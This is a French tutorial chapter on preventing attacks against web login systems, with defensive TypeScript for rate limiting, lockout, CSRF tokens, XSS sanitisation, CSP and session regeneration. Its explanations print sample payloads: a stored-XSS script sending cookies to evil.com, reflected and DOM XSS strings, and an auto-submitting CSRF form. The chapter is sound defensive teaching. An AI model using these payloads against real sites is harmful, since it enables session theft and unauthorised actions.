# Chapitre 10 : Prévention des attaques

## 📋 Dans ce chapitre

- Les attaques courantes et comment les prévenir
- Brute-force et credential stuffing
- CSRF (Cross-Site Request Forgery)
- XSS (Cross-Site Scripting)
- Session fixation et hijacking
- Rate limiting et monitoring
- Captcha et défenses automatisées

---

## 10.1 Attaque Brute-Force

### 10.1.1 Qu'est-ce que le brute-force ?

**Principe :** Tester systématiquement toutes les combinaisons possibles jusqu'à trouver le bon mot de passe.

```
Attaquant teste :
├─ password        ❌
├─ password123     ❌
├─ admin           ❌
├─ qwerty          ❌
├─ 12345678        ✅ Trouvé !
└─ ...
```

**Vitesse d'attaque moderne :**
- **CPU** : ~1 million de tentatives/seconde (MD5)
- **GPU** : ~10 milliards de tentatives/seconde (MD5)
- **Bcrypt** : ~1,000 tentatives/seconde (c'est le but !)

### 10.1.2 Protection : Rate Limiting

```typescript
// middleware/rateLimiter.ts
import rateLimit from 'express-rate-limit';
import RedisStore from 'rate-limit-redis';
import { createClient } from 'redis';

const redisClient = createClient({
    url: process.env.REDIS_URL
});
await redisClient.connect();

/**
 * Rate limiter global par IP
 */
export const loginRateLimiter = rateLimit({
    store: new RedisStore({
        client: redisClient,
        prefix: 'rl:login:ip:'
    }),
    windowMs: 15 * 60 * 1000,  // 15 minutes
    max: 5,  // 5 tentatives max
    message: 'Too many login attempts. Please try again in 15 minutes.',
    standardHeaders: true,
    legacyHeaders: false,
    handler: (req, res) => {
        res.status(429).json({
            error: 'Too many attempts',
            retryAfter: Math.ceil(req.rateLimit.resetTime! / 1000)
        });
    }
});

/**
 * Rate limiter par compte (email)
 */
export async function accountRateLimiter(
    req: Request,
    res: Response,
    next: NextFunction
) {
    const email = req.body.email;
    if (!email) return next();
    
    const key = `rl:login:email:${email}`;
    const attempts = await redisClient.incr(key);
    
    if (attempts === 1) {
        await redisClient.expire(key, 15 * 60);  // 15 minutes
    }
    
    if (attempts > 5) {
        return res.status(429).json({
            error: 'Too many attempts for this account. Try again later.'
        });
    }
    
    next();
}

// Utilisation
router.post(
    '/login',
    loginRateLimiter,        // Par IP
    accountRateLimiter,      // Par email
    authController.login
);
```

### 10.1.3 Protection : Progressive Delay

```typescript
// services/auth.service.ts
export const authService = {
    async login(email: string, password: string) {
        const user = await prisma.user.findUnique({ where: { email } });
        
        if (!user) {
            // Délai progressif même si l'utilisateur n'existe pas
            await this.applyProgressiveDelay(0);
            throw new Error('Invalid credentials');
        }
        
        // Appliquer un délai basé sur le nombre d'échecs
        await this.applyProgressiveDelay(user.failedLoginAttempts);
        
        const isValid = await PasswordHasher.verify(user.passwordHash, password);
        
        if (!isValid) {
            await this.handleFailedLogin(user.id);
            throw new Error('Invalid credentials');
        }
        
        // Login réussi...
    },
    
    /**
     * Délai progressif : plus il y a d'échecs, plus c'est lent
     */
    async applyProgressiveDelay(failedAttempts: number): Promise<void> {
        // 0 échecs : 0ms
        // 1 échec : 1 seconde
        // 2 échecs : 2 secondes
        // 3 échecs : 4 secondes
        // 4 échecs : 8 secondes
        // 5+ échecs : 16 secondes
        
        const delay = Math.min(
            Math.pow(2, failedAttempts) * 1000,
            16000  // Max 16 secondes
        );
        
        await new Promise(resolve => setTimeout(resolve, delay));
    }
};
```

### 10.1.4 Protection : Verrouillage temporaire

```typescript
// Déjà vu au chapitre 6, rappel :
async function handleFailedLogin(userId: string) {
    const user = await prisma.user.findUnique({ where: { id: userId } });
    const attempts = user.failedLoginAttempts + 1;
    
    const MAX_ATTEMPTS = 5;
    const LOCK_DURATION = 30 * 60 * 1000;  // 30 minutes
    
    if (attempts >= MAX_ATTEMPTS) {
        // Verrouiller le compte
        await prisma.user.update({
            where: { id: userId },
            data: {
                failedLoginAttempts: attempts,
                lockedUntil: new Date(Date.now() + LOCK_DURATION)
            }
        });
        
        // Envoyer un email d'alerte
        await emailService.sendAccountLockedEmail(user.email);
    } else {
        await prisma.user.update({
            where: { id: userId },
            data: { failedLoginAttempts: attempts }
        });
    }
}
```

---

## 10.2 Credential Stuffing

### 10.2.1 Qu'est-ce que le credential stuffing ?

**Principe :** Utiliser des paires email/password volées d'autres sites pour tenter de se connecter.

```
Attaquant obtient 10 millions de credentials depuis une fuite de données :
└─ user1@example.com : password123
└─ user2@example.com : qwerty
└─ ...

Puis teste automatiquement sur votre site :
├─ user1@example.com : password123  ✅ Succès (utilisateur réutilise son password)
├─ user2@example.com : qwerty       ❌ Échec
└─ ...
```

### 10.2.2 Protection : Détecter les patterns anormaux

```typescript
// services/security.service.ts
export class SecurityService {
    /**
     * Détecter une attaque credential stuffing
     */
    static async detectCredentialStuffing(
        ipAddress: string,
        timeWindow: number = 60000  // 1 minute
    ): Promise<boolean> {
        const recentAttempts = await prisma.loginLog.count({
            where: {
                ipAddress,
                timestamp: {
                    gte: new Date(Date.now() - timeWindow)
                },
                success: false
            }
        });
        
        // Si plus de 10 échecs en 1 minute depuis la même IP
        if (recentAttempts > 10) {
            return true;
        }
        
        // Vérifier si plusieurs comptes différents sont visés
        const targetedAccounts = await prisma.loginLog.groupBy({
            by: ['userId'],
            where: {
                ipAddress,
                timestamp: {
                    gte: new Date(Date.now() - timeWindow)
                }
            }
        });
        
        // Si plus de 5 comptes différents ciblés
        if (targetedAccounts.length > 5) {
            return true;
        }
        
        return false;
    }
    
    /**
     * Bloquer une IP suspecte
     */
    static async blockIP(ipAddress: string, duration: number = 3600000): Promise<void> {
        await prisma.blockedIP.create({
            data: {
                ipAddress,
                reason: 'Credential stuffing detected',
                expiresAt: new Date(Date.now() + duration)
            }
        });
        
        console.warn(`🚨 IP blocked: ${ipAddress}`);
    }
}

// Middleware
export async function checkBlockedIP(req: Request, res: Response, next: NextFunction) {
    const ipAddress = req.ip || 'unknown';
    
    const blocked = await prisma.blockedIP.findFirst({
        where: {
            ipAddress,
            expiresAt: { gt: new Date() }
        }
    });
    
    if (blocked) {
        return res.status(403).json({
            error: 'Your IP has been temporarily blocked',
            reason: blocked.reason
        });
    }
    
    // Détecter credential stuffing
    if (await SecurityService.detectCredentialStuffing(ipAddress)) {
        await SecurityService.blockIP(ipAddress);
        
        return res.status(429).json({
            error: 'Suspicious activity detected. Your IP has been blocked.'
        });
    }
    
    next();
}
```

---

## 10.3 CSRF (Cross-Site Request Forgery)

### 10.3.1 Comment fonctionne CSRF ?

```
1. Utilisateur se connecte sur mon-site.com
   → Reçoit un cookie de session

2. Utilisateur visite site-malveillant.com (sans se déconnecter)

3. site-malveillant.com contient :
   <form action="https://mon-site.com/api/transfer" method="POST">
     <input name="to" value="attacker-account">
     <input name="amount" value="1000">
   </form>
   <script>document.forms[0].submit()</script>

4. Le navigateur envoie automatiquement le cookie de session !
   → Requête authentifiée exécutée sans consentement de l'utilisateur
```

### 10.3.2 Protection : SameSite Cookie

```typescript
// ✅ Solution la plus simple et efficace
res.cookie('token', token, {
    httpOnly: true,
    secure: true,
    sameSite: 'strict',  // ⭐ Clé de la protection CSRF
    maxAge: 7 * 24 * 60 * 60 * 1000
});

// Options :
// - 'strict' : Cookie JAMAIS envoyé cross-site (recommandé)
// - 'lax' : Cookie envoyé pour navigation GET (défaut moderne)
// - 'none' : Cookie toujours envoyé (nécessite secure: true)
```

### 10.3.3 Protection : CSRF Token

**Pour les cas où SameSite n'est pas suffisant :**

```typescript
// utils/csrf.ts
import crypto from 'crypto';

const CSRF_SECRETS = new Map<string, string>();

/**
 * Générer un token CSRF
 */
export function generateCSRFToken(sessionId: string): string {
    const token = crypto.randomBytes(32).toString('hex');
    CSRF_SECRETS.set(sessionId, token);
    
    // Expiration après 1 heure
    setTimeout(() => {
        CSRF_SECRETS.delete(sessionId);
    }, 60 * 60 * 1000);
    
    return token;
}

/**
 * Vérifier un token CSRF
 */
export function verifyCSRFToken(sessionId: string, token: string): boolean {
    const storedToken = CSRF_SECRETS.get(sessionId);
    return storedToken === token;
}

// Middleware
export function csrfProtection(req: Request, res: Response, next: NextFunction) {
    // Ignorer GET, HEAD, OPTIONS (safe methods)
    if (['GET', 'HEAD', 'OPTIONS'].includes(req.method)) {
        return next();
    }
    
    const csrfToken = req.headers['x-csrf-token'] as string;
    const sessionId = req.session?.id;
    
    if (!csrfToken || !sessionId) {
        return res.status(403).json({ error: 'CSRF token missing' });
    }
    
    if (!verifyCSRFToken(sessionId, csrfToken)) {
        return res.status(403).json({ error: 'Invalid CSRF token' });
    }
    
    next();
}

// Endpoint pour obtenir un CSRF token
router.get('/csrf-token', authMiddleware, (req, res) => {
    const sessionId = req.session.id;
    const csrfToken = generateCSRFToken(sessionId);
    
    res.json({ csrfToken });
});

// Utilisation
app.use(csrfProtection);  // Sur toutes les routes sensibles
```

**Frontend (React) :**

```typescript
// hooks/useCSRF.ts
import { useEffect, useState } from 'react';

export function useCSRF() {
    const [csrfToken, setCSRFToken] = useState<string>('');
    
    useEffect(() => {
        fetch('/api/csrf-token')
            .then(res => res.json())
            .then(data => setCSRFToken(data.csrfToken));
    }, []);
    
    return csrfToken;
}

// Utilisation dans un formulaire
function TransferForm() {
    const csrfToken = useCSRF();
    
    const handleSubmit = async (e: FormEvent) => {
        e.preventDefault();
        
        await fetch('/api/transfer', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'X-CSRF-Token': csrfToken  // ⭐ Inclure le token
            },
            body: JSON.stringify({ to, amount })
        });
    };
    
    return <form onSubmit={handleSubmit}>...</form>;
}
```

---

## 10.4 XSS (Cross-Site Scripting)

### 10.4.1 Types de XSS

**Reflected XSS (Non persistant) :**

```
URL malveillante :
https://mon-site.com/search?q=<script>alert(document.cookie)</script>

Si le site affiche directement le paramètre 'q' :
→ Le script s'exécute dans le navigateur de la victime
```

**Stored XSS (Persistant) :**

```
Attaquant poste un commentaire :
"Super article ! <script>fetch('https://evil.com?c='+document.cookie)</script>"

Si le site affiche le commentaire sans échapper :
→ Tous les visiteurs exécutent le script
→ Leurs cookies sont envoyés à evil.com
```

**DOM-based XSS :**

```javascript
// Code vulnérable
const username = new URLSearchParams(window.location.search).get('user');
document.getElementById('welcome').innerHTML = `Welcome ${username}`;

// URL : ?user=<img src=x onerror=alert(1)>
// → Script exécuté
```

### 10.4.2 Protection : Échappement et sanitization

**Backend : Échapper les données**

```typescript
import validator from 'validator';
import { escape } from 'html-escaper';

// ✅ Échapper avant stockage ou affichage
function sanitizeInput(input: string): string {
    return escape(input);  // Convertit < > & " ' en entités HTML
}

// Exemple
const userInput = '<script>alert("XSS")</script>';
const safe = sanitizeInput(userInput);
console.log(safe);  // &lt;script&gt;alert(&quot;XSS&quot;)&lt;/script&gt;

// Validation stricte pour les emails
if (!validator.isEmail(email)) {
    throw new Error('Invalid email');
}

// Whitelist pour les URLs
if (!validator.isURL(url, { protocols: ['http', 'https'] })) {
    throw new Error('Invalid URL');
}
```

**Frontend : React échappe automatiquement**

```tsx
// ✅ React échappe automatiquement par défaut
function UserComment({ comment }: { comment: string }) {
    return <div>{comment}</div>;  // Sécurisé, pas de XSS possible
}

// ❌ dangerouslySetInnerHTML = vulnérable !
function UnsafeComment({ comment }: { comment: string }) {
    return <div dangerouslySetInnerHTML={{ __html: comment }} />;  // ⚠️ DANGER
}

// ✅ Si HTML nécessaire, utiliser DOMPurify
import DOMPurify from 'dompurify';

function SafeHTML({ html }: { html: string }) {
    const clean = DOMPurify.sanitize(html, {
        ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'p'],
        ALLOWED_ATTR: ['href']
    });
    
    return <div dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

### 10.4.3 Protection : Content Security Policy (CSP)

```typescript
import helmet from 'helmet';

app.use(helmet.contentSecurityPolicy({
    directives: {
        defaultSrc: ["'self'"],
        scriptSrc: [
            "'self'",
            // Autoriser uniquement les scripts de votre domaine
            // Pas de 'unsafe-inline' ni 'unsafe-eval' !
        ],
        styleSrc: ["'self'", "'unsafe-inline'"],  // CSS inline parfois nécessaire
        imgSrc: ["'self'", "data:", "https:"],
        connectSrc: ["'self'", process.env.API_URL],
        fontSrc: ["'self'"],
        objectSrc: ["'none'"],
        upgradeInsecureRequests: [],
    }
}));

// Avec CSP, même si du code malveillant est injecté, il ne s'exécutera pas !
```

---

## 10.5 Session Hijacking et Fixation

### 10.5.1 Session Hijacking

**Principe :** Voler le token/cookie de session d'un utilisateur.

**Vecteurs d'attaque :**
1. XSS (voler le cookie via JavaScript)
2. Man-in-the-Middle (réseau non sécurisé)
3. Malware sur l'ordinateur de la victime

**Protections :**

```typescript
// 1. Cookies httpOnly (JavaScript ne peut pas y accéder)
res.cookie('token', token, {
    httpOnly: true,  // ⭐ Protection XSS
    secure: true,    // ⭐ HTTPS uniquement
    sameSite: 'strict'
});

// 2. Régénérer le token après login
async function login(email: string, password: string) {
    const user = await authenticateUser(email, password);
    
    // Révoquer les anciens tokens
    await prisma.refreshToken.updateMany({
        where: { userId: user.id, revokedAt: null },
        data: { revokedAt: new Date() }
    });
    
    // Générer de nouveaux tokens
    const newToken = generateToken(user);
    return newToken;
}

// 3. Vérifier l'empreinte du client
async function verifyFingerprint(req: Request) {
    const currentFingerprint = {
        userAgent: req.get('user-agent'),
        ipAddress: req.ip,
        acceptLanguage: req.get('accept-language')
    };
    
    const storedFingerprint = req.session.fingerprint;
    
    // Si l'empreinte change drastiquement → Session hijacking possible
    if (
        storedFingerprint &&
        storedFingerprint.userAgent !== currentFingerprint.userAgent
    ) {
        throw new Error('Session hijacking detected');
    }
    
    // Stocker l'empreinte lors du login
    req.session.fingerprint = currentFingerprint;
}
```

### 10.5.2 Session Fixation

**Principe :** Forcer un utilisateur à utiliser un session ID contrôlé par l'attaquant.

```
1. Attaquant obtient un session ID : SESSION_123
2. Attaquant envoie à la victime : mon-site.com?sessionId=SESSION_123
3. Victime se connecte (réutilise SESSION_123)
4. Attaquant utilise SESSION_123 → Accès au compte de la victime
```

**Protection :**

```typescript
// ✅ Régénérer le session ID après login
app.post('/login', async (req, res) => {
    const user = await authenticateUser(req.body.email, req.body.password);
    
    // ⭐ Régénérer la session (nouveau ID)
    req.session.regenerate((err) => {
        if (err) {
            return res.status(500).json({ error: 'Login failed' });
        }
        
        req.session.userId = user.id;
        res.json({ message: 'Login successful' });
    });
});
```

---

## 10.6 Captcha et défenses automatisées

### 10.6.1 Intégration reCAPTCHA

```typescript
// services/captcha.service.ts
import axios from 'axios';

const RECAPTCHA_SECRET = process.env.RECAPTCHA_SECRET_KEY!;

export class CaptchaService {
    /**
     * Vérifier un token reCAPTCHA
     */
    static async verify(token: string, ipAddress: string): Promise<boolean> {
        try {
            const response = await axios.post(
                'https://www.google.com/recaptcha/api/siteverify',
                null,
                {
                    params: {
                        secret: RECAPTCHA_SECRET,
                        response: token,
                        remoteip: ipAddress
                    }
                }
            );
            
            const { success, score } = response.data;
            
            // reCAPTCHA v3 retourne un score 0.0 - 1.0
            // 0.0 = très probablement un bot
            // 1.0 = très probablement humain
            
            return success && score >= 0.5;  // Seuil ajustable
        } catch (error) {
            console.error('Captcha verification failed:', error);
            return false;
        }
    }
}

// Middleware
export async function requireCaptcha(req: Request, res: Response, next: NextFunction) {
    const captchaToken = req.body.captchaToken;
    
    if (!captchaToken) {
        return res.status(400).json({ error: 'Captcha token required' });
    }
    
    const isValid = await CaptchaService.verify(captchaToken, req.ip!);
    
    if (!isValid) {
        return res.status(403).json({ error: 'Captcha verification failed' });
    }
    
    next();
}

// Utilisation (seulement sur login/register)
router.post('/login', requireCaptcha, authController.login);
router.post('/register', requireCaptcha, authController.register);
```

**Frontend :**

```tsx
import ReCAPTCHA from 'react-google-recaptcha';

function LoginForm() {
    const [captchaToken, setCaptchaToken] = useState<string>('');
    
    const handleSubmit = async (e: FormEvent) => {
        e.preventDefault();
        
        if (!captchaToken) {
            alert('Please complete the captcha');
            return;
        }
        
        await fetch('/api/auth/login', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                email,
                password,
                captchaToken  // ⭐ Inclure le token
            })
        });
    };
    
    return (
        <form onSubmit={handleSubmit}>
            <input type="email" value={email} onChange={...} />
            <input type="password" value={password} onChange={...} />
            
            <ReCAPTCHA
                sitekey={process.env.REACT_APP_RECAPTCHA_SITE_KEY!}
                onChange={setCaptchaToken}
            />
            
            <button type="submit">Login</button>
        </form>
    );
}
```

---

## 📝 Résumé du chapitre

✅ **Ce qu'il faut retenir :**

1. **Brute-force** : Rate limiting + progressive delay + verrouillage temporaire
2. **Credential stuffing** : Détecter patterns anormaux + bloquer IPs suspectes
3. **CSRF** : SameSite cookies + CSRF tokens pour les cas complexes
4. **XSS** : Échapper toutes les entrées + CSP + jamais dangerouslySetInnerHTML sans sanitization
5. **Session hijacking** : httpOnly cookies + régénérer après login + vérifier empreinte
6. **Captcha** : Sur login/register pour bloquer les bots

---

## 🎯 Quiz du chapitre

**Question 1 :** Quelle est la différence entre brute-force et credential stuffing ?

<details>
<summary>Voir la réponse</summary>

- **Brute-force** : Tester toutes les combinaisons possibles (lent)
- **Credential stuffing** : Utiliser des credentials volés d'autres sites (rapide et efficace si les utilisateurs réutilisent leurs passwords)
</details>

**Question 2 :** Pourquoi SameSite='strict' protège contre CSRF ?

<details>
<summary>Voir la réponse</summary>

Le navigateur ne transmet JAMAIS le cookie lors d'une requête provenant d'un autre site. Même si un site malveillant tente de soumettre un formulaire vers votre site, le cookie d'authentification ne sera pas envoyé.
</details>

---

**Prochaine étape :** [Chapitre 11 - Stockage sécurisé des tokens](./chapitre-11-stockage-securise-tokens.md)

